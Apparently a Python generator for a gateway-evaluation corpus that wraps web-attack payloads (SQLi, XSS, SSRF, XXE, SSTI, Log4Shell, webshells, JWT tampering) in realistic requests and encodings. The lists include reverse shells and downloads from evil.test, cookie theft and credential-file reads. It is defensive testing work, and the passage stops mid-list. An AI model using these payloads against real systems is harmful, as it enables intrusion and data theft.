#!/usr/bin/env python3
"""Build the disguised-attack evaluation corpus.

Every attack here is wrapped so that it looks like ordinary application
traffic: valid JSON or forms, browser User-Agents, benign field names,
realistic endpoints and an encoding layer (unicode escapes, HTML entities,
base64, fullwidth characters, zero-width joiners, SQL comments, JWT
segments).  The point is to test whether the gateway catches the *payload*
rather than a scanner signature.

Usage:
  python3 scripts/disguised_corpus.py --out /tmp/corpus_disguised.json
  python3 scripts/disguised_corpus.py --out /tmp/corpus_disguised.json \
      --per-category 200 --normals 2000
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import json
import random
import urllib.parse
from pathlib import Path

BROWSER_UAS = [
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
]

NAMES = ["kim", "lee", "park", "choi", "jung", "han", "seo", "lim", "kang", "yoon"]
MAILS = ["customer", "editor", "support", "ops", "dev", "sales", "billing", "hello"]
DOMAINS = ["example.com", "shop.test", "portal.local", "app.example.org"]

FULLWIDTH = {ord(c): ord(full) for c, full in zip(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'\"<>/\\(){}[]$;|&*.-",
    "ａｂｃｄｅｆｇｈｉｊｋｌｍｎｏｐｑｒｓｔｕｖｗｘｙｚＡＢＣＤＥＦＧＨＩＪＫＬＭＮＯＰＱＲＳＴＵＶＷＸＹＺ０１２３４５６７８９＇＂＜＞／＼（）｛｝［］＄；｜＆＊．－",
)}


def b64(value: str) -> str:
    return base64.b64encode(value.encode()).decode()


def b64url(value: str) -> str:
    return base64.urlsafe_b64encode(value.encode()).decode().rstrip("=")


def pct(value: str) -> str:
    return urllib.parse.quote(value, safe="")


def double_pct(value: str) -> str:
    return urllib.parse.quote(pct(value), safe="")


def unicode_escape(value: str) -> str:
    out = []
    for char in value:
        if char in "<>'\"/\\&" or ord(char) > 127:
            out.append(f"\\u{ord(char):04x}")
        else:
            out.append(char)
    return "".join(out)


def html_escape(value: str) -> str:
    return (
        value.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
        .replace("'", "&apos;")
        .replace("/", "&sol;")
    )


def fullwidth(value: str) -> str:
    return value.translate(FULLWIDTH)


def zerowidth(value: str) -> str:
    out = []
    for index, char in enumerate(value):
        out.append(char)
        if index % 4 == 3:
            out.append("\u200b")
    return "".join(out)


def sql_comments(value: str) -> str:
    for keyword in ["UNION", "SELECT", "OR", "AND", "SLEEP", "WAITFOR", "BENCHMARK", "UPDATE"]:
        if keyword in value.upper():
            start = value.upper().find(keyword)
            value = value[:start] + value[start:start + 2] + "/**/" + value[start + 2:]
    return value


def encode_views(payload: str, index: int) -> list[tuple[str, str]]:
    """Return (field value, encoding label) choices for one payload."""
    views = [
        (payload, "raw"),
        (pct(payload), "percent"),
        (double_pct(payload), "double-percent"),
        (unicode_escape(payload), "unicode"),
        (html_escape(payload), "html-entity"),
        (b64(payload), "base64"),
        (fullwidth(payload), "fullwidth"),
        (zerowidth(payload), "zero-width"),
        (sql_comments(payload), "sql-comment"),
        (payload.upper() if payload.isascii() else payload, "upper"),
    ]
    return views


def jitem(
    identifier: str,
    category: str,
    label: str,
    split: str,
    method: str,
    path: str,
    headers: dict[str, str],
    body: str | None = None,
    query: str | None = None,
    content_type: str | None = None,
    source: str = "disguised",
) -> dict:
    return {
        "id": identifier,
        "source": source,
        "category": category,
        "label": label,
        "split": split,
        "method": method,
        "path": path,
        "query": query,
        "headers": headers,
        "body": body,
        "content_type": content_type,
    }


def browser_headers(index: int, extra: dict[str, str] | None = None) -> dict[str, str]:
    headers = {
        "User-Agent": BROWSER_UAS[index % len(BROWSER_UAS)],
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "ko-KR,ko;q=0.9,en-US;q=0.8",
        "Origin": "https://app.example.com",
        "Referer": "https://app.example.com/dashboard",
        "X-Requested-With": "XMLHttpRequest",
    }
    if extra:
        headers.update(extra)
    return headers


def json_body(value: object) -> str:
    return json.dumps(value, ensure_ascii=False, separators=(",", ":"))


def form_body(value: dict[str, str]) -> str:
    return urllib.parse.urlencode(value)


def split_for(identifier: str) -> str:
    digest = int(hashlib.sha256(identifier.encode()).hexdigest()[:8], 16)
    return "train" if digest % 100 < 65 else "heldout"


def emit(items: list[dict], identifier: str, category: str, label: str, **kwargs) -> None:
    items.append(
        jitem(identifier, category, label, split_for(identifier), **kwargs)
    )


# ---------------------------------------------------------------------------
# 1. SQL injection inside a valid JSON document
# ---------------------------------------------------------------------------
SQLI = [
    "admin@example.com' OR '1'='1",
    "admin'--",
    "1' AND 1=1--",
    "1' AND SLEEP(5)--",
    "' UNION SELECT username,password FROM users--",
    "-1 UNION ALL SELECT NULL,@@version,NULL--",
    "1' OR EXISTS(SELECT 1 FROM users)--",
    "1' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
    "1' OR 1=1 LIMIT 1--",
    "1' OR 0x31=0x31--",
    "1' UNION SELECT load_file('/etc/passwd')--",
    "1' OR extractvalue(1,concat(0x7e,version()))--",
    "admin' OR 'x'='x' #",
    "1' AND BENCHMARK(10000000,MD5(1))--",
    "1' OR TRUE--",
    "1' UNION SELECT 1,group_concat(table_name) FROM information_schema.tables--",
    "1' WAITFOR DELAY '0:0:5'--",
    "1' OR 'a'='a' /*",
    "1') OR ('1'='1",
    "1' INTO OUTFILE '/tmp/x'--",
]


def sqli_json(items: list[dict], per: int) -> None:
    paths = ["/api/auth/login", "/api/users/lookup", "/api/orders/search", "/api/reports/filter"]
    for index in range(per):
        payload, encoding = encode_views(SQLI[index % len(SQLI)], index)[index % 10]
        body = json_body({
            "email": f"user{index}@{DOMAINS[index % len(DOMAINS)]}",
            "password": "Summer2024!",
            "remember": True,
            "returnTo": "/dashboard",
            "filter": payload if encoding != "raw" else f"user{index}@example.com",
        })
        if encoding == "raw":
            body = json_body({
                "email": payload,
                "password": "Summer2024!",
                "remember": True,
                "returnTo": "/dashboard",
            })
        emit(items, f"sqli-json-{index:04d}", "sqli_json", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index),
             body=body, content_type="application/json")


# ---------------------------------------------------------------------------
# 2. SQL injection encoded as base64 inside JSON
# ---------------------------------------------------------------------------
def sqli_base64(items: list[dict], per: int) -> None:
    paths = ["/api/search", "/api/admin/query", "/api/items"]
    for index in range(per):
        payload = SQLI[index % len(SQLI)]
        for suffix in ["", " ORDER BY 1--", " LIMIT 1--"]:
            payload = payload if index % 3 == 0 else SQLI[index % len(SQLI)] + suffix
            break
        body = json_body({
            "query": b64(payload),
            "encoding": "base64",
            "page": index % 7 + 1,
            "pageSize": 20,
        })
        emit(items, f"sqli-b64-{index:04d}", "sqli_base64", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index, {"Content-Encoding": "identity"}),
             body=body, content_type="application/json")


# ---------------------------------------------------------------------------
# 3. XSS hidden in JSON fields
# ---------------------------------------------------------------------------
XSS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(document.cookie)>",
    "<svg onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "<a href=javascript:alert(1)>click</a>",
    "<details open ontoggle=alert(1)>",
    "<body onpageshow=alert(1)>",
    "<math href=javascript:alert(1)>x</math>",
    "<script src=//cdn.example.com/x.js></script>",
    "<img src=x onerror=fetch('//evil.test?c='+document.cookie)>",
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "<svg><animate onbegin=alert(1) attributeName=x>",
    "<input autofocus onfocus=alert(1)>",
    "<video><source onerror=alert(1)>",
    "<style>@import '//evil.test/x.css'</style>",
    "<meta http-equiv=refresh content='0;url=//evil.test'>",
    "<object data=javascript:alert(1)>",
    "<form action=javascript:alert(1)><input type=submit>",
    "<img src=1 onerror=prompt(1)>",
    "<script>eval(atob('YWxlcnQoMSk='))</script>",
]


def xss_json(items: list[dict], per: int) -> None:
    paths = ["/api/comments", "/api/profile", "/api/tickets", "/api/notes"]
    for index in range(per):
        payload, encoding = encode_views(XSS[index % len(XSS)], index)[index % 10]
        body = json_body({
            "author": f"{NAMES[index % len(NAMES)]}{index}",
            "message": f"안녕하세요, 문의드립니다. {payload}",
            "rating": index % 5 + 1,
            "notify": False,
        })
        emit(items, f"xss-json-{index:04d}", "xss_json", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index),
             body=body, content_type="application/json")


# ---------------------------------------------------------------------------
# 4. Path traversal in upload / download metadata
# ---------------------------------------------------------------------------
TRAVERSAL = [
    "../../../../etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "....//....//....//etc/passwd",
    "..\\..\\..\\..\\windows\\win.ini",
    "/var/www/html/.env",
    "../../.git/config",
    "../../../wp-config.php",
    "../../../../root/.ssh/id_rsa",
    "../../../../proc/self/environ",
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "/proc/1/root/etc/passwd",
    "..%c0%af..%c0%af..%c0%afetc/passwd",
    "..%ef%bc%8f..%ef%bc%8fetc/passwd",
    "../../../../etc/passwd%00.png",
    "/static/..%2f..%2f..%2fetc%2fpasswd",
    "../../../../.aws/credentials",
    "../../../../var/run/secrets/kubernetes.io/serviceaccount/token",
    "C:\\windows\\win.ini",
    "/download?file=../../etc/passwd",
]


def traversal_json(items: list[dict], per: int) -> None:
    paths = ["/api/files/download", "/api/attachments", "/api/export", "/api/avatar"]
    for index in range(per):
        payload, _ = encode_views(TRAVERSAL[index % len(TRAVERSAL)], index)[index % 10]
        if index % 4 == 0:
            body = None
            query = urllib.parse.urlencode({"file": payload, "token": f"t{index}", "v": "2"})
            method = "GET"
        else:
            body = json_body({
                "fileId": f"doc-{index:05d}",
                "fileName": payload,
                "bucket": "uploads",
                "signed": True,
            })
            query = None
            method = "POST"
        emit(items, f"traversal-{index:04d}", "traversal", "attack",
             method=method, path=paths[index % len(paths)],
             headers=browser_headers(index), body=body, query=query,
             content_type="application/json" if body else None)


# ---------------------------------------------------------------------------
# 5. Command injection with benign-looking values
# ---------------------------------------------------------------------------
CMDI = [
    "example.com; id",
    "example.com|whoami",
    "example.com\ncat /etc/passwd",
    "example.com$(id)",
    "example.com`uname -a`",
    "example.com&&curl http://evil.test/x",
    "example.com;sleep 5",
    "example.com|nc -e /bin/sh 10.0.0.1 4444",
    "example.com;bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
    "report;powershell -enc SQBFAFgA",
    "example.com${IFS}id",
    "example.com;cat${IFS}/etc/passwd",
    "example.com%0aid",
    "a;id;b",
    "x|cat /etc/hosts",
    "example.com;python3 -c 'import os;os.system(\"id\")'",
    "example.com;chmod +x /tmp/x",
    "example.com;wget http://evil.test/x -O /tmp/x",
    "example.com;rm -rf /tmp/x",
    "example.com;ps aux",
]


def cmdi_json(items: list[dict], per: int) -> None:
    paths = ["/api/tools/ping", "/api/tools/dns", "/api/backup", "/api/convert"]
    for index in range(per):
        payload, encoding = encode_views(CMDI[index % len(CMDI)], index)[index % 10]
        body = json_body({
            "host": payload,
            "count": 4,
            "timeout": 30,
            "format": "json",
        })
        emit(items, f"cmdi-{index:04d}", "cmdi", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index), body=body,
             content_type="application/json")


# ---------------------------------------------------------------------------
# 6. SSRF via URL fields
# ---------------------------------------------------------------------------
SSRF = [
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    "http://127.0.0.1:6379/",
    "http://127.0.0.1:9200/_cat/indices",
    "http://localhost:8500/v1/catalog/services",
    "http://2130706433/",
    "http://0177.0.0.1/",
    "http://0x7f000001/",
    "http://127.1/",
    "http://[::1]:8080/admin",
    "http://100.100.100.200/latest/meta-data/",
    "http://169.254.170.2/v2/credentials",
    "http://kubernetes.default.svc/api/v1/namespaces",
    "gopher://127.0.0.1:6379/_INFO",
    "file:///etc/passwd",
    "http://10.0.0.1:8080/internal",
    "http://192.168.0.1/",
    "http://127.0.0.1.nip.io/",
    "http://app.example.com@169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/role",
]


def ssrf_json(items: list[dict], per: int) -> None:
    paths = ["/api/integrations/webhook", "/api/avatar/fetch", "/api/import/url", "/api/preview"]
    for index in range(per):
        payload, encoding = encode_views(SSRF[index % len(SSRF)], index)[index % 10]
        body = json_body({
            "url": payload,
            "method": "GET",
            "followRedirects": True,
            "timeoutMs": 5000,
        })
        emit(items, f"ssrf-{index:04d}", "ssrf", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index), body=body,
             content_type="application/json")


# ---------------------------------------------------------------------------
# 7. XXE inside a valid SOAP / XML document
# ---------------------------------------------------------------------------
XXE = [
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><foo>&xxe;</foo>',
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>',
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
    '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.test/x.dtd">%xxe;]><foo>x</foo>',
    '<!DOCTYPE data [<!ENTITY file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><data>&file;</data>',
    '<!DOCTYPE data [<!ENTITY file SYSTEM "file:///root/.ssh/id_rsa">]><data>&file;</data>',
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>',
    '<!DOCTYPE foo [<!ENTITY xxe PUBLIC "-//x//y" "file:///etc/passwd">]><foo>&xxe;</foo>',
    '<!DOCTYPE foo [<!ENTITY a "a"><!ENTITY b "&a;&a;&a;"><!ENTITY c "&b;&b;&b;">]><foo>&c;</foo>',
]


def xxe_xml(items: list[dict], per: int) -> None:
    paths = ["/api/soap", "/api/xml/import", "/api/feed", "/api/svg/upload"]
    for index in range(per):
        payload = XXE[index % len(XXE)]
        if index % 3 == 0:
            soap = (
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
                f"<soap:Body>{payload}</soap:Body></soap:Envelope>"
            )
        elif index % 3 == 1:
            soap = f'<?xml version="1.0"?>{payload}'
        else:
            soap = b64(f'<?xml version="1.0"?>{payload}')
        if index % 3 == 2:
            body = json_body({"document": soap, "encoding": "base64", "format": "xml"})
            content_type = "application/json"
        else:
            body = soap
            content_type = "application/xml"
        emit(items, f"xxe-{index:04d}", "xxe", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index, {"SOAPAction": "urn:process"}),
             body=body, content_type=content_type)


# ---------------------------------------------------------------------------
# 8. Server-side template injection in template/message fields
# ---------------------------------------------------------------------------
SSTI = [
    "Hello {{7*7}}",
    "{{config.items()}}",
    "{{''.__class__.__mro__[1].__subclasses__()}}",
    "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
    "${7*7}",
    "${T(java.lang.Runtime).getRuntime().exec('id')}",
    "<%= 7*7 %>",
    "<%= system('id') %>",
    "#{7*7}",
    "*{7*7}",
    "{% for x in range(3) %}x{% endfor %}",
    "{{ lipsum.__globals__['os'].popen('id').read() }}",
    "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
    "{{ joiner.__init__.__globals__.os.popen('id').read() }}",
    "{{ url_for.__globals__['os'].popen('id').read() }}",
    "{{ get_flashed_messages.__globals__['os'].popen('id').read() }}",
    "${{7*7}}",
    "[% 7*7 %]",
    "{7*7}",
    "{{7*7}}${7*7}<%=7*7%>",
]


def ssti_json(items: list[dict], per: int) -> None:
    paths = ["/api/notifications/preview", "/api/templates/render", "/api/email/preview", "/api/reports"]
    for index in range(per):
        payload, encoding = encode_views(SSTI[index % len(SSTI)], index)[index % 10]
        body = json_body({
            "template": "order-confirmation",
            "subject": f"주문 확인 {index}",
            "body": f"안녕하세요 {NAMES[index % len(NAMES)]}님, {payload}",
            "locale": "ko-KR",
            "send": False,
        })
        emit(items, f"ssti-{index:04d}", "ssti", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index), body=body,
             content_type="application/json")


# ---------------------------------------------------------------------------
# 9. LDAP filter injection in login
# ---------------------------------------------------------------------------
LDAP = [
    "*)(uid=*",
    "admin*)((|userPassword=*",
    "*)(objectClass=*",
    "x)(|(objectClass=*",
    "admin)(&(password=*))",
    "*)(mail=*",
    "*)(cn=*))(|(cn=*",
    "\\2a)(uid=*",
    "x)(|(uid=*)(uid=admin))",
    "admin*",
]


def ldap_json(items: list[dict], per: int) -> None:
    paths = ["/api/auth/ldap", "/api/login", "/api/directory/search"]
    for index in range(per):
        payload, encoding = encode_views(LDAP[index % len(LDAP)], index)[index % 10]
        body = json_body({
            "username": payload,
            "password": "Passw0rd!",
            "domain": "corp.example.com",
        })
        emit(items, f"ldap-{index:04d}", "ldap", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index), body=body,
             content_type="application/json")


# ---------------------------------------------------------------------------
# 10. NoSQL operator injection with valid credentials
# ---------------------------------------------------------------------------
NOSQL = [
    '{"$ne": ""}',
    '{"$gt": ""}',
    '{"$regex": ".*"}',
    '{"$where": "1==1"}',
    '{"$exists": true}',
    '{"$in": ["admin", "root"]}',
    '{"$nin": []}',
    '{"$or": [{"role": "admin"}, {"role": "user"}]}',
]


def nosql_json(items: list[dict], per: int) -> None:
    paths = ["/api/auth/login", "/api/users/find", "/api/session"]
    for index in range(per):
        operator = NOSQL[index % len(NOSQL)]
        if index % 3 == 0:
            body = json_body({
                "email": "admin@example.com",
                "password": json.loads(operator),
                "remember": True,
            })
        elif index % 3 == 1:
            body = json_body({
                "email": json.loads(operator),
                "password": "Summer2024!",
            })
        else:
            query = f"username=admin&password[$ne]=&remember=1"
            emit(items, f"nosql-{index:04d}", "nosql", "attack",
                 method="POST", path=paths[index % len(paths)],
                 headers=browser_headers(index, {"Content-Type": "application/x-www-form-urlencoded"}),
                 body=query, content_type="application/x-www-form-urlencoded")
            continue
        emit(items, f"nosql-{index:04d}", "nosql", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index), body=body,
             content_type="application/json")


# ---------------------------------------------------------------------------
# 11. Log4Shell hidden in ordinary headers
# ---------------------------------------------------------------------------
JNDI = [
    "${jndi:ldap://evil.test/a}",
    "${jndi:rmi://evil.test/a}",
    "${jndi:dns://evil.test/a}",
    "${jndi:ldaps://evil.test/a}",
    "${${lower:j}ndi:ldap://evil.test/a}",
    "${${upper:j}ndi:ldap://evil.test/a}",
    "${jndi:${lower:l}dap://evil.test/a}",
    "${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap://evil.test/a}",
    "${jndi:ldap://127.0.0.1:1389/a}",
    "${jndi:ldap://169.254.169.254/a}",
]


def log4shell(items: list[dict], per: int) -> None:
    paths = ["/api/profile", "/api/search", "/api/settings", "/api/health"]
    headers_pool = ["User-Agent", "Referer", "X-Api-Version", "X-Forwarded-For", "X-Client-Id"]
    for index in range(per):
        payload = JNDI[index % len(JNDI)]
        header = headers_pool[index % len(headers_pool)]
        extra = {header: f"v1.0 {payload}" if header != "User-Agent" else payload}
        headers = browser_headers(index, extra)
        emit(items, f"log4shell-{index:04d}", "log4shell", "attack",
             method="GET", path=f"{paths[index % len(paths)]}?tab=overview&page={index % 5}",
             headers=headers, body=None, content_type=None)


# ---------------------------------------------------------------------------
# 12. CRLF / header injection in cookies and redirects
# ---------------------------------------------------------------------------
CRLF = [
    "%0d%0aSet-Cookie: pwned=1",
    "%0d%0aLocation: //evil.test",
    "%0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK",
    "%0aSet-Cookie: pwned=1",
    "%E5%98%8A%E5%98%8DSet-Cookie: pwned=1",
    "%c0%8d%c0%8aSet-Cookie: pwned=1",
    "%0d%0aX-Forwarded-Host: evil.test",
    "%0d%0aSet-Cookie: session=attacker",
    "%0d%0aRefresh: 0;url=//evil.test",
    "%0d%0aAccess-Control-Allow-Origin: *",
]


def crlf(items: list[dict], per: int) -> None:
    for index in range(per):
        payload = CRLF[index % len(CRLF)]
        if index % 2 == 0:
            query = urllib.parse.urlencode({"next": f"/account{payload}", "lang": "ko"})
            emit(items, f"crlf-{index:04d}", "crlf", "attack",
                 method="GET", path="/api/redirect", headers=browser_headers(index),
                 query=query, body=None, content_type=None)
        else:
            headers = browser_headers(index, {"Cookie": f"sid=abc123; theme=light{payload}"})
            emit(items, f"crlf-{index:04d}", "crlf", "attack",
                 method="GET", path="/api/session/refresh",
                 headers=headers, body=None, content_type=None)


# ---------------------------------------------------------------------------
# 13. Open redirect disguised as a same-site return path
# ---------------------------------------------------------------------------
REDIRECT = [
    "https://app.example.com@evil.test/login",
    "//evil.test/login",
    "https:\\\\evil.test",
    "https:/\\evil.test",
    "/\\/evil.test",
    "https://app.example.com.evil.test/",
    "//evil%2etest/",
    "https://evil.test#app.example.com",
    "https://evil.test?app.example.com",
    "//app.example.com@evil.test",
]


def open_redirect(items: list[dict], per: int) -> None:
    for index in range(per):
        payload = REDIRECT[index % len(REDIRECT)]
        query = urllib.parse.urlencode({
            "next": payload,
            "state": f"s{index:05d}",
            "scope": "profile",
        })
        emit(items, f"redirect-{index:04d}", "open_redirect", "attack",
             method="GET", path="/api/oauth/callback", query=query,
             headers=browser_headers(index), body=None, content_type=None)


# ---------------------------------------------------------------------------
# 14. Deserialisation payloads inside JSON fields
# ---------------------------------------------------------------------------
DESER = [
    'O:8:"stdClass":2:{s:4:"role";s:5:"admin";s:4:"name";s:3:"kim";}',
    'O:7:"Example":1:{s:1:"x";s:1:"y";}',
    'a:2:{i:0;s:1:"a";i:1;s:1:"b";}',
    "rO0ABXNyABdqYXZhLmxhbmcuUnVudGltZQ==",
    "aced0005737200116a6176612e6c616e672e52756e74696d65",
    "java.lang.Runtime",
    "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl",
    "!!python/object/apply:os.system ['id']",
    "!!python/object/new:subprocess.Popen [['id']]",
    "--- !ruby/object:Gem::Installer",
    "_$$ND_FUNC$$_function(){return 1}()",
    '{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}',
    "phar:///tmp/x.phar",
    "gASVHgAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==",
]


def deserialization(items: list[dict], per: int) -> None:
    paths = ["/api/import/session", "/api/integrations/callback", "/api/cache/restore", "/api/state"]
    for index in range(per):
        payload = DESER[index % len(DESER)]
        if index % 3 == 2:
            body = json_body({"payload": b64(payload), "format": "binary", "version": 2})
        else:
            body = json_body({"payload": payload, "format": "auto", "version": 2})
        emit(items, f"deser-{index:04d}", "deserialization", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index), body=body,
             content_type="application/json")


# ---------------------------------------------------------------------------
# 15. Webshell upload disguised as an image
# ---------------------------------------------------------------------------
WEBSHELL = [
    "GIF89a<?php system($_GET['c']); ?>",
    "<?php system($_GET['c']); ?>",
    "<?php eval($_POST['x']); ?>",
    "<?php passthru($_REQUEST['cmd']); ?>",
    "GIF89a<?php /* image */ system($_GET['c']); ?>",
    "PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
    "<?=`$_GET[0]`?>",
    "<?php $x=create_function('',$_POST['x']); ?>",
    "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>",
    "powershell -nop -w hidden -enc SQBFAFgA",
]


def webshell(items: list[dict], per: int) -> None:
    for index in range(per):
        payload = WEBSHELL[index % len(WEBSHELL)]
        boundary = f"----WebKitFormBoundary{index:016x}"
        filename = ["photo.jpg", "invoice.png", "avatar.gif", "report.pdf"][index % 4]
        body = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'
            "Content-Type: image/gif\r\n\r\n"
            f"{payload}\r\n"
            f"--{boundary}\r\n"
            'Content-Disposition: form-data; name="album"\r\n\r\n'
            f"uploads/{index}\r\n"
            f"--{boundary}--\r\n"
        )
        emit(items, f"webshell-{index:04d}", "webshell_upload", "attack",
             method="POST", path="/api/upload/avatar",
             headers=browser_headers(index),
             body=body, content_type=f"multipart/form-data; boundary={boundary}")


# ---------------------------------------------------------------------------
# 16. Prototype pollution in JSON settings
# ---------------------------------------------------------------------------
POLLUTION = [
    '{"__proto__":{"isAdmin":true}}',
    '{"constructor":{"prototype":{"isAdmin":true}}}',
    '{"__proto__":{"role":"admin","verified":true}}',
    '{"settings":{"__proto__":{"debug":true}}}',
    '{"constructor.prototype.polluted":"yes"}',
    '{"__proto__":{"toString":"x"}}',
    '{"a":{"__proto__":{"b":1}}}',
    '{"__proto__":[{"admin":true}]}',
]


def prototype_pollution(items: list[dict], per: int) -> None:
    paths = ["/api/settings", "/api/users/preferences", "/api/config/merge"]
    for index in range(per):
        extra = json.loads(POLLUTION[index % len(POLLUTION)])
        body = {
            "theme": "light",
            "locale": "ko-KR",
            "notifications": {"email": True},
        }
        body.update(extra)
        emit(items, f"pollution-{index:04d}", "prototype_pollution", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index), body=json_body(body),
             content_type="application/json")


# ---------------------------------------------------------------------------
# 17. GraphQL injection inside a valid query document
# ---------------------------------------------------------------------------
GRAPHQL = [
    'query { user(id: "1\' OR 1=1--") { email role } }',
    'query { search(text: "<script>alert(1)</script>") { id title } }',
    'query { user(id: "../../../../etc/passwd") { name } }',
    'mutation { updateProfile(input: {bio: "${7*7}"}) { ok } }',
    'query { __schema { types { name fields { name } } } }',
    'query { users(filter: "{\\"$ne\\": null}") { id } }',
    'query { node(id: "1; cat /etc/passwd") { id } }',
    'query { user(id: "http://169.254.169.254/latest/meta-data/") { name } }',
    'query { posts(where: {title: {contains: "\\" OR 1=1--"}}) { id } }',
    'query { a: __typename b: __typename c: __typename }',
]


def graphql_injection(items: list[dict], per: int) -> None:
    paths = ["/graphql", "/api/graphql", "/graphql/v1"]
    for index in range(per):
        payload = GRAPHQL[index % len(GRAPHQL)]
        body = json_body({
            "query": payload,
            "variables": {"first": 20, "locale": "ko"},
            "operationName": None,
        })
        emit(items, f"graphql-{index:04d}", "graphql_injection", "attack",
             method="POST", path=paths[index % len(paths)],
             headers=browser_headers(index), body=body,
             content_type="application/json")


# ---------------------------------------------------------------------------
# 18. JWT tampering with a plausible bearer token
# ---------------------------------------------------------------------------
def jwt(header: dict, claims: dict) -> str:
    return (
        b64url(json.dumps(header, separators=(",", ":")))
        + "."
        + b64url(json.dumps(claims, separators=(",", ":")))
        + "."
        + b64url("signature")
    )


JWTS = [
    jwt({"alg": "none", "typ": "JWT"}, {"sub": "1001", "role": "admin"}),
    jwt({"alg": "HS256", "typ": "JWT"}, {"sub": "1001", "role": "admin", "email": "admin@example.com"}),
    jwt({"alg": "HS256", "kid": "../../../../etc/passwd"}, {"sub": "1001"}),
    jwt({"alg": "HS256", "jku": "http://evil.test/jwks.json"}, {"sub": "1001"}),
    jwt({"alg": "RS256", "typ": "JWT"}, {"sub": "1", "isAdmin": True}),
]


def jwt_tamper(items: list[dict], per: int) -> None:
    paths = ["/api/account", "/api/admin/users", "/api/billing"]
    for index in range(per):
        token = JWTS[index % len(JWTS)]
        if index % 2 == 0:
            headers = browser_headers(index, {"Authorization": f"Bearer {token}"})
            body = None
            method = "GET"
        else:
            headers = browser_headers(index)
            body = json_body({"token": token, "refresh": False})
            method = "POST"
        emit(items, f"jwt-{index:04d}", "jwt_tamper", "attack",
             method=method, path=paths[index % len(paths)],
             headers=headers, body=body,
             content_type="application/json" if body else None)


# ---------------------------------------------------------------------------
# 19. HTTP parameter pollution / duplicate parameters
# ---------------------------------------------------------------------------
def hpp(items: list[dict], per: int) -> None:
    for index in range(per):
        if index % 3 == 0:
            injected = pct("1' OR '1'='1")
            query = f"id={index}&id={injected}&sort=name&order=asc"
            emit(items, f"hpp-{index:04d}", "hpp", "attack",
                 method="GET", path="/api/orders", query=query,
                 headers=browser_headers(index), body=None, content_type=None)
        elif index % 3 == 1:
            body = (
                f'{{"role":"user","role":"admin","id":{index},'
                f'"profile":{{"name":"kim","name":"admin"}}}}'
            )
            emit(items, f"hpp-{index:04d}", "hpp", "attack",
                 method="POST", path="/api/users/update",
                 headers=browser_headers(index), body=body,
                 content_type="application/json")
        else:
            query = urllib.parse.urlencode({
                "filter": "active",
                "filter": "1) OR (1=1",
                "page": index % 9,
            })
            emit(items, f"hpp-{index:04d}", "hpp", "attack",
                 method="GET", path="/api/items/search", query=query,
                 headers=browser_headers(index), body=None, content_type=None)


# ---------------------------------------------------------------------------
# 20. Host header / cache poisoning
# ---------------------------------------------------------------------------
def host_header(items: list[dict], per: int) -> None:
    hosts = [
        "evil.test",
        "app.example.com.evil.test",
        "evil.test#app.example.com",
        "169.254.169.254",
